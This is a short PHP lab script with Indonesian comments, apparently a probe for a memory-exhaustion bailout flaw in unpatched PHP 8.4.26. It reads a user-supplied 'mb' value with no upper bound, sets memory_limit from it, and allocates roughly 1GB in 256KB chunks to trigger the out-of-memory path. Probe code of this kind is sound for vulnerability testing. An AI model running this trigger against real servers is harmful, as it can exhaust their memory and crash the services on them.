<?php
/**
 * LAB ONLY - modul cve109618 (Zend OOM Bailout probe).
 * Target: PHP 8.4.26 (belum patch) -> longjmp/bailout saat memory_limit terlampaui.
 */
$mb = max(1, (int)($_GET['mb'] ?? 128));
@ini_set('memory_limit', $mb . 'M');
header('Content-Type: text/plain; charset=utf-8');

// alokasi bertahap sampai kena memory_limit
$chunks = [];
for ($i = 0; $i < 4096; $i++) {
    $chunks[] = str_repeat('X', 262144); // 256KB per chunk
}
echo "allocated " . count($chunks) . " chunks\n";
